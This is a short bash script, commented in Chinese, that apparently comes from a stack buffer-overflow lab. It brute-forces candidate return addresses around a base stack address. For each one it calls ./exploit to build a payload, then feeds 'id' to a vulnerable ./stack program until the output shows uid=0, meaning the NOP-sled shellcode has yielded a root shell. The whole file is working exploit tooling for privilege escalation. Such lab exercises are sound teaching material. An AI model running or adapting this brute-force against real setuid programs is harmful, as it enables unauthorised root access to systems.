#!/bin/bash
# 在当前 VM 里扫一段栈地址，找出能让 stack 跳进 NOP 雪橇的那个返回地址
cd /tmp || exit 1
base=0xfffffda4
for i in $(seq -1500 1500); do
    a=$(printf '0x%08x' $((base + 100 + i * 4)))
    ./exploit "$a" >/dev/null 2>&1
    out=$(echo id | ./stack 2>/dev/null)
    if echo "$out" | grep -q 'uid=0'; then
        echo "HIT $a"
        echo "$out"
        exit 0
    fi
done
echo "NO HIT"
